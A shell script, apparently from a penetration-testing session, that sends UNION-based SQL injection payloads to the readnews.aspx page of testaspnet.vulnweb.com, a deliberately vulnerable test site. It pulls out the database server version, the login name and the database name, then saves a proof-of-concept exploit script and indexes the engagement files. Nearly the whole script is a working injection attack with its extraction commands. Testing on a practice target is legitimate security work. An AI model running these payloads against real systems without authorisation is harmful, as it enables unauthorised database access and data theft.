set +e
echo "=== EXTRACT DATA VIA UNION (confirm real impact) ==="
U="http://testaspnet.vulnweb.com/readnews.aspx"
for P in "1 UNION SELECT NULL,NULL,@@VERSION,NULL" "1 UNION SELECT NULL,NULL,SUSER_SNAME(),NULL" "1 UNION SELECT NULL,NULL,DB_NAME(),NULL"; do
  echo "--- $P"
  curl -s -G --data-urlencode "id=$P" "$U" --max-time 25 \
    | tr -d '\r' \
    | grep -oiE 'Microsoft SQL Server[^<]{0,60}|SQL Server [0-9.]+|dbo|sa|master|acublog' | sort -u | head -4
done

echo
echo "=== SAVE REFERENCE POC ==="
mkdir -p /root/engagements/testaspnet.vulnweb.com/exploits/sqli-readnews
cp -f /root/poc_sqli_readnews.sh /root/engagements/testaspnet.vulnweb.com/exploits/sqli-readnews/ 2>/dev/null
chmod +x /root/engagements/testaspnet.vulnweb.com/exploits/sqli-readnews/poc_sqli_readnews.sh 2>/dev/null
exploit-save testaspnet.vulnweb.com sqli-readnews /root/poc_sqli_readnews.sh "UNION SQLi in readnews.aspx?id, 4 columns, reads DB version and principal" 2>&1
echo
echo "=== INDEX ==="
find /root/engagements/testaspnet.vulnweb.com -type f -printf '%s %p\n' 2>/dev/null | sort -k2

echo
echo "=== MISSION ==="
bash /root/mon-exploit.sh 2>&1 | sed -n '1,12p;/FINDINGS/,/LAST TEXT/p' | head -30
